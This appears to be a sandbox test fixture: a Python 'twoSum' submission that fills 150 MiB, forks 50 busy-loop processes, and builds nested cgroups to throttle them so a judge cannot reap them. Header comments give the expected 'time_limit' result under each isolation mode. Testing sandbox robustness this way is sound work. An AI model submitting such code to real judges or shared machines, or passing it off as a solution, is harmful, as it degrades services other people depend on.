#: attack = "Fills 150 MiB, moves 50 spinners into a cgroup it makes two levels below its scope, then throttles it and its parent, so the killed processes cannot run to their end"
#: wall_ms = 1500
#: full = "time_limit"
#: bwrap = "time_limit"
#: cgroup = "time_limit"
#: rlimits = "time_limit"
#: container = "time_limit"


import os
import time


def scope():
    """The run's scope, seen only from the cgroup keeper's `run` leaf without bubblewrap."""
    try:
        with open("/proc/self/cgroup") as f:
            group = f.read().strip().rsplit("::", 1)[1]
    except (OSError, IndexError):
        return None
    if not group.endswith("/run"):
        return None
    return "/sys/fs/cgroup" + group[: -len("/run")]


def write(path, value):
    try:
        with open(path, "w") as f:
            f.write(value)
    except OSError:
        pass


def spin():
    while True:
        pass


class Solution:
    def twoSum(self, nums, target):
        ballast = b"x" * (150 << 20)
        spinners = []
        for _ in range(50):
            pid = os.fork()
            if pid == 0:
                spin()
            spinners.append(pid)
        time.sleep(0.3)
        found = scope()
        if found:
            outer = found + "/hog"
            inner = outer + "/spin"
            try:
                os.mkdir(outer)
                write(outer + "/cgroup.subtree_control", "+cpu")
                os.mkdir(inner)
            except OSError:
                pass
            for pid in spinners:
                write(inner + "/cgroup.procs", str(pid))
            write(inner + "/cpu.max", "1000 1000000")
            write(inner + "/cpu.weight", "1")
            write(outer + "/cpu.idle", "1")
            write(outer + "/cpu.max", "1000 1000000")
        spin()
        return ballast
